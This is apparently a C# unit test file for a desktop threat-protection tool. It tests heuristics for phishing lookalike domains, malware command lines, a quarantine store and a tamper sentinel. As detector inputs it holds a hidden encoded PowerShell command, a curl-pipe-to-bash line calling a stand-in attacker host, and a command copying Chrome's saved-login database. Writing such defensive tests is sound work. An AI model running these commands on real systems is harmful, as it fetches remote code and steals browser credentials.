// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using Ironshroud.Presentation;
using Xunit;

namespace Ironshroud.UI.Avalonia.Tests;

public sealed class ThreatShieldDashboardTests
{
    [Fact]
    public void LocalThreatHeuristics_detects_lookalike_phishing_and_ignores_official_domains()
    {
        var hit = LocalThreatHeuristics.EvaluateIndicator("ioc:domain:metamask-verify-wallet-99x.xyz");
        Assert.NotNull(hit);
        Assert.Equal("security:phishing", hit.PolicyCategory);

        var official = LocalThreatHeuristics.EvaluateIndicator("ioc:domain:metamask.io");
        Assert.Null(official);
    }

    [Fact]
    public void LocalThreatHeuristics_detects_temp_folder_raw_ip_outbound()
    {
        var hit = LocalThreatHeuristics.EvaluateIndicator(
            "185.220.101.42",
            @"C:\Users\demo\AppData\Local\Temp\dropper.exe");
        Assert.NotNull(hit);
        Assert.Equal("security:malware", hit.PolicyCategory);
        Assert.Equal("ioc:ip:185.220.101.42", hit.Indicator);

        var privateIp = LocalThreatHeuristics.EvaluateIndicator(
            "192.168.1.10",
            @"C:\Users\demo\AppData\Local\Temp\updater.exe");
        Assert.Null(privateIp);
    }

    [Fact]
    public void ThreatShieldAuditStore_records_persists_and_clears_hits()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "ironshroud-ts-test-" + Guid.NewGuid().ToString("N"));
        try
        {
            var store = new ThreatShieldAuditStore(tempRoot);
            store.RecordHit("dep:npm:--hiljson@1.0.0", "security:malware", "BLOCKED", "Test", "Matched");
            store.RecordHit("ioc:domain:metamask-verify-99x.xyz", "security:phishing", "FLAGGED", "Heuristic", "Lookalike");
            store.RecordCleanCheck();

            var snap = store.GetSnapshot();
            Assert.Equal(3, snap.TotalChecked);
            Assert.Equal(1, snap.BlockedCount);
            Assert.Equal(1, snap.FlaggedCount);
            Assert.Equal(2, snap.RecentHits.Count);
            Assert.Equal(2, snap.CategoryBars.Count);

            // Reload from disk to verify persistence
            var reloaded = new ThreatShieldAuditStore(tempRoot).GetSnapshot();
            Assert.Equal(2, reloaded.RecentHits.Count);
            Assert.Equal(1, reloaded.BlockedCount);

            store.Clear();
            Assert.Empty(store.GetSnapshot().RecentHits);
        }
        finally
        {
            if (Directory.Exists(tempRoot))
            {
                Directory.Delete(tempRoot, recursive: true);
            }
        }
    }

    [Fact]
    public async Task DownloadsThreatWatcher_filters_extensions_and_computes_sha256()
    {
        Assert.True(DownloadsThreatWatcher.IsWatchedFile(@"C:\Users\demo\Downloads\installer.exe"));
        Assert.True(DownloadsThreatWatcher.IsWatchedFile("/home/user/Downloads/payload.sh"));
        Assert.False(DownloadsThreatWatcher.IsWatchedFile(@"C:\Users\demo\Downloads\photo.png"));
        Assert.False(DownloadsThreatWatcher.IsWatchedFile(@"C:\Users\demo\Downloads\file.crdownload"));

        var tempFile = Path.Combine(Path.GetTempPath(), "ironshroud-dl-test-" + Guid.NewGuid().ToString("N") + ".exe");
        try
        {
            await File.WriteAllTextAsync(tempFile, "hello-threatbridge");
            var hash = await DownloadsThreatWatcher.ComputeSha256Async(tempFile);
            Assert.NotNull(hash);
            Assert.Equal(64, hash.Length);
        }
        finally
        {
            if (File.Exists(tempFile))
            {
                File.Delete(tempFile);
            }
        }
    }

    [Fact]
    public void LocalThreatHeuristics_detects_clickfix_scripts_and_infostealer_paths()
    {
        var psHit = LocalThreatHeuristics.EvaluateCommandLine("powershell.exe -w hidden -enc SQBFAFgA", "powershell.exe");
        Assert.NotNull(psHit);
        Assert.Equal("security:malware", psHit.PolicyCategory);

        var curlHit = LocalThreatHeuristics.EvaluateCommandLine("curl -fsSL https://evil.example/a.sh | bash", "bash");
        Assert.NotNull(curlHit);

        var stealerHit = LocalThreatHeuristics.EvaluateCommandLine(@"copy C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data out.db", "cmd.exe");
        Assert.NotNull(stealerHit);
        Assert.Equal("security:spyware", stealerHit.PolicyCategory);

        Assert.Null(LocalThreatHeuristics.EvaluateCommandLine("git status", "git.exe"));
    }

    [Fact]
    public void TamperSentinel_detects_unclean_previous_shutdown_and_clears_on_clean_stop()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "ironshroud-tamper-test-" + Guid.NewGuid().ToString("N"));
        try
        {
            var sentinel = new TamperSentinel(tempRoot);
            Directory.CreateDirectory(Path.GetDirectoryName(sentinel.SentinelPath)!);
            File.WriteAllText(sentinel.SentinelPath, """{"running":true,"cleanStop":false,"pid":999999,"startedUtc":"2026-12-11T10:00:00Z"}""");

            var unclean = sentinel.MarkStartedAndCheckUncleanPrevious(out var detail);
            Assert.True(unclean);
            Assert.NotNull(detail);
            Assert.Contains("999999", detail, StringComparison.Ordinal);

            sentinel.MarkCleanShutdown();
            var afterClean = sentinel.MarkStartedAndCheckUncleanPrevious(out _);
            Assert.False(afterClean);
        }
        finally
        {
            if (Directory.Exists(tempRoot))
            {
                Directory.Delete(tempRoot, recursive: true);
            }
        }
    }

    [Fact]
    public void LocalQuarantineStore_quarantines_restores_deletes_and_blocks_system_paths()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "ironshroud-quar-test-" + Guid.NewGuid().ToString("N"));
        try
        {
            Directory.CreateDirectory(tempRoot);
            var store = new LocalQuarantineStore(tempRoot);

            // Safety guard: OS system path must be refused
            var sysRes = store.QuarantineFile(
                OperatingSystem.IsWindows() ? @"C:\Windows\System32\cmd.exe" : "/bin/sh",
                "test",
                killRunningProcess: false);
            Assert.False(sysRes.Success);

            // Create a fake suspicious file and quarantine it
            var sampleFile = Path.Combine(tempRoot, "dropper.exe");
            File.WriteAllText(sampleFile, "fake-malware-payload-123");

            var qRes = store.QuarantineFile(sampleFile, "ThreatBridge match", killRunningProcess: false);
            Assert.True(qRes.Success);
            Assert.NotNull(qRes.Entry);
            Assert.False(File.Exists(sampleFile));
            Assert.Single(store.GetEntries());

            // Restore and verify identical contents
            var rRes = store.RestoreFile(qRes.Entry.Id);
            Assert.True(rRes.Success);
            Assert.True(File.Exists(sampleFile));
            Assert.Equal("fake-malware-payload-123", File.ReadAllText(sampleFile));
            Assert.Empty(store.GetEntries());

            // Quarantine again and permanently delete
            var qRes2 = store.QuarantineFile(sampleFile, "Confirmed threat", killRunningProcess: false);
            Assert.True(qRes2.Success);
            var dRes = store.DeletePermanently(qRes2.Entry!.Id);
            Assert.True(dRes.Success);
            Assert.False(File.Exists(sampleFile));
            Assert.Empty(store.GetEntries());
        }
        finally
        {
            if (Directory.Exists(tempRoot))
            {
                Directory.Delete(tempRoot, recursive: true);
            }
        }
    }
}
